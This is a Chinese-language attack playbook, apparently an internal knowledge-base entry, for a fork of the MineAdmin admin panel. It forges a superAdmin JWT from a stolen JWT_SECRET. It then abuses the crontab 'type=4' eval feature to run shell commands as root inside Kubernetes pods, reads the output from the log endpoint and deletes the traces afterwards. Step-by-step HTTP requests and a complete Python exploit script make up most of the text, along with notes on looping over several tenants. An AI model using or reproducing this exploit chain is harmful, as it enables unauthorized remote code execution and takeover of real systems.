# MineAdmin 分叉后台：JWT_SECRET 离线伪造 superAdmin → crontab type=4 容器内 root

> 配套条目：
> - kb 625（只读版：伪造 token 过 getInfo，多租户验证方法/forge.py）
> - kb 568（MineAdmin JWT key 来源与默认值判定口径）
> - kb 587（p3/p6 另一代守卫，negative）
> 本条只讲**伪造会话之后如何落到 root 命令执行**，不重复 forge.py 全文。

## 0. 原理

MineAdmin 分叉的 Hyperf 配置：

```php
'key' => InMemory::base64Encoded(env('JWT_SECRET')),  // HMAC key = base64_decode(字面值)
'alg' => new Sha256(),                                // HS256
```

- 服务端验签后**只按 payload.id 从库里取用户**，payload 的 username/user_type 不参与鉴权；
  `jti` 需为 `"{jwt_scene}_{id}"` 形式（scene 默认 default）。
- `setting/crontab` 控制器：`type=4` 的记录在 run 时把 `target` 字段当 **PHP 代码 eval**；
  target 里用反引号包住 shell 即等于任意命令执行，返回/异常写入日志表。
- 该命名空间只做端点级中间件 + 权限码校验；superAdmin 的 `codes=["*"]` 通配，因此伪造会话可直接用。
- 命令在 API 容器内执行：实测 uid=0(root)，K8s pod（cc-admin-api-*），不同租户不同 pod/网段。

前提：
1. 拿到与目标同源的 JWT_SECRET（`.env` / `.env.bak_*` / 容器文件 / 之前的 crontab eval 通道）。
2. 目标存在 `/api/setting/crontab/{index,save,run,logPageList,delete}`。
3. 出网可达目标域名。

## 1. 伪造令牌

header：`{"typ":"JWT","alg":"HS256"}`

payload：

```json
{"jti":"default_1","iat":<now>,"nbf":<now>,"exp":<now+3600>,
 "id":1,"username":"superAdmin","user_type":"100","status":1,"jwt_scene":"default"}
```

签名：`base64url(HMAC-SHA256(base64decode(JWT_SECRET), header_b64 + "." + payload_b64))`

## 2. 只读验证（先确认密钥/id 同源）

```bash
curl -sk --noproxy '*' \
  -H "Authorization: Bearer $T" \
  "https://p2-admin.<suffix>/api/system/getInfo"
```

判据：HTTP 200 + `success:true` + `data.user.id=1` + `roles:["superAdmin"]` + `codes:["*"]`。

- 401 `{"success":false,"code":1001,"message":"用户异常或未登录，请重新登录"}` = 该面板密钥不同 / 库里无 id=1。
- 多副本部署偶发 401，等 4s 重试一次（实测 p2 首发 401、重试 200）。
- 返回体 `data.user.secret` 属敏感字段，不要落报告。

## 3. 确认越过 crontab 端点级中间件

```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $T" \
  "https://p2-admin.<suffix>/api/setting/crontab/index"
```

期望：200 `code=200`，返回真实任务列表（含 type=3 等）。  
注意：同一 token 打 `/api/system/user/index` 可能仍 401 —— 这是端点级差异，不代表 token 无效。

## 4. 写任务

```http
POST /api/setting/crontab/save HTTP/1.1
Host: p2-admin.<suffix>
Authorization: Bearer <T>
Content-Type: application/json

{"name":"artx_x1","type":4,"rule":"0 0 0 1 1 *",
 "target":"throw new \\Exception((string)`id; hostname; hostname -i; echo -n EGRESS=; curl -s -m 5 https://ifconfig.me; echo`);",
 "parameter":"","singleton":1,"status":1}
```

期望：200 `{"success":true,"code":200,"data":{"id":<N>}}`。

约束：
- `target` ≤400 字符；不要嵌套反引号、不要在反引号内放未转义引号。
- 长复合命令会被吞成 PHP `Unclosed '('`，分多次跑或写文件。
- JSON 里 `\Exception` 的反斜杠要写成 `\\`。
- `rule` 只是计划表达式（示例 `0 0 0 1 1 *`），不影响手动 run。

## 5. 立即执行

```json
POST /api/setting/crontab/run
{"id":<N>}
```

期望：200 `{"success":true,"code":200,"data":[]}`。

## 6. 取回显

```http
GET /api/setting/crontab/logPageList?orderBy=created_at&orderType=desc&crontab_id=<N>
Authorization: Bearer <T>
```

判据：`items[0].status == 2` 且 `items[0].exception_info` 为命令输出，例如：

```
uid=0(root) gid=0(root) groups=0(root)
cc-admin-api-66cd659d97-lxznl
10.99.135.9
EGRESS=...
```

多租户循环 p2/p4/p5/p7（串行 ≥3s），每套的 pod 名、内网 IP、出口各不相同，可作为"打到不同实例"的证据。

## 7. 清理

```http
DELETE /api/setting/crontab/delete
Content-Type: application/json

{"ids":[431,432,433]}
```

期望 200 `{"success":true,"code":200}`。

**坑**：body 必须是 `ids` 数组；写成 `{"id":[...]}` 返回 code 500 操作失败。

## 8. 失败排查

| 现象 | 原因 |
|---|---|
| 全站 401 code1001 | 密钥不同源；或 id=1 不在库；或 jti 被黑名单；多副本先重试 |
| getInfo 200 但 crontab/index 401 | 该部署端点级中间件未放行 crontab |
| save 200 但 run 500 | target PHP 语法错（反斜杠未双写、反引号嵌套） |
| logPageList 无 status=2 | 任务失败/未执行；用 crontab_id 过滤 |
| 回显为空但 status=2 | 命令无输出或被墙，先用 `id; hostname` |
| delete 500 | 用了 `{"id":[...]}`，改 `{"ids":[...]}` |
| 500 "A token is required" | p3/p6 另一代守卫，本条不适用（见 kb 587） |

## 9. 脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MineAdmin 分叉：JWT_SECRET 离线自签 superAdmin → setting/crontab type=4 → 容器内 root 执行
用法:
  python mineadmin_crontab_rce.py --base https://p2-admin.example.com \
      --secret '<JWT_SECRET>' --check
  python mineadmin_crontab_rce.py --base https://p2-admin.example.com \
      --secret '<JWT_SECRET>' --cmd 'id; hostname; hostname -i' --cleanup
依赖: requests（--proxy socks5h://127.0.0.1:10808 可选）
注意: KEY = base64.b64decode(JWT_SECRET)，不是字面串。
"""
import argparse, base64, hashlib, hmac, json, time, sys
import requests


def b64u(x: bytes) -> str:
    return base64.urlsafe_b64encode(x).rstrip(b"=").decode()


def forge(secret_b64: str, uid: int = 1, username: str = "superAdmin",
          user_type: str = "100", ttl: int = 3600, jti: str = None) -> str:
    header = b64u(json.dumps({"typ": "JWT", "alg": "HS256"},
                             separators=(",", ":")).encode())
    now = int(time.time())
    payload = {
        "jti": jti or f"default_{uid}",
        "iat": now, "nbf": now, "exp": now + ttl,
        "id": uid, "username": username,
        "user_type": str(user_type), "status": 1,
        "jwt_scene": "default",
    }
    body = b64u(json.dumps(payload, separators=(",", ":")).encode())
    key = base64.b64decode(secret_b64)
    sig = b64u(hmac.new(key, f"{header}.{body}".encode(), hashlib.sha256).digest())
    return f"{header}.{body}.{sig}"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="https://p2-admin.<suffix>")
    ap.add_argument("--secret", required=True, help="JWT_SECRET 字面值(base64)")
    ap.add_argument("--id", type=int, default=1)
    ap.add_argument("--user", default="superAdmin")
    ap.add_argument("--cmd", default="id; hostname; hostname -i")
    ap.add_argument("--name", default=f"artx_{int(time.time()) % 100000}")
    ap.add_argument("--proxy", default=None)
    ap.add_argument("--check", action="store_true", help="只打 getInfo")
    ap.add_argument("--cleanup", action="store_true", help="完成后删除任务")
    ap.add_argument("--sleep", type=float, default=1.0)
    a = ap.parse_args()

    s = requests.Session()
    if a.proxy:
        s.proxies = {"http": a.proxy, "https": a.proxy}
    s.headers.update({"User-Agent": "Mozilla/5.0"})
    base = a.base.rstrip("/")
    tok = forge(a.secret, a.id, a.user)
    H = {"Authorization": f"Bearer {tok}"}

    # 1) getInfo（多副本抖动重试一次）
    for attempt in (1, 2):
        r = s.get(f"{base}/api/system/getInfo", headers=H, timeout=20, verify=False)
        if r.status_code == 200:
            break
        if attempt == 1:
            time.sleep(4)
    print(f"[getInfo] HTTP {r.status_code} {len(r.content)}B")
    if r.status_code != 200:
        print(r.text[:300]); sys.exit(1)
    d = r.json().get("data", {})
    print("  user:", d.get("user", {}).get("id"),
          d.get("user", {}).get("username"), "roles:", d.get("roles"))
    if a.check:
        return

    # 2) 端点级中间件确认
    r = s.get(f"{base}/api/setting/crontab/index", headers=H, timeout=20, verify=False)
    print(f"[crontab/index] HTTP {r.status_code} code={r.json().get('code')}")
    if r.status_code != 200:
        sys.exit("crontab 端点未放行")

    # 3) save type=4（反引号内 shell）
    target = "throw new \\Exception((string)`" + a.cmd + "`);"
    body = {"name": a.name, "type": 4, "rule": "0 0 0 1 1 *",
            "target": target, "parameter": "", "singleton": 1, "status": 1}
    r = s.post(f"{base}/api/setting/crontab/save", headers=H, json=body,
               timeout=20, verify=False)
    print(f"[save] HTTP {r.status_code} {r.text[:200]}")
    tid = r.json().get("data", {}).get("id")
    if not tid:
        sys.exit("save 未返回 id")

    # 4) run
    time.sleep(a.sleep)
    r = s.post(f"{base}/api/setting/crontab/run", headers=H,
               json={"id": tid}, timeout=20, verify=False)
    print(f"[run] HTTP {r.status_code} {r.text[:200]}")

    # 5) 日志回显
    time.sleep(2)
    r = s.get(f"{base}/api/setting/crontab/logPageList", headers=H,
              params={"orderBy": "created_at", "orderType": "desc",
                      "crontab_id": tid}, timeout=20, verify=False)
    items = r.json().get("data", {}).get("items") or r.json().get("data") or []
    if isinstance(items, dict):
        items = items.get("items", [])
    for it in items[:3]:
        print(f"[log] status={it.get('status')}\n{it.get('exception_info')}")

    # 6) 清理（body 必须是 ids）
    if a.cleanup:
        r = s.delete(f"{base}/api/setting/crontab/delete", headers=H,
                     json={"ids": [tid]}, timeout=20, verify=False)
        print(f"[delete] HTTP {r.status_code} {r.text[:200]}")


if __name__ == "__main__":
    import urllib3; urllib3.disable_warnings()
    main()
```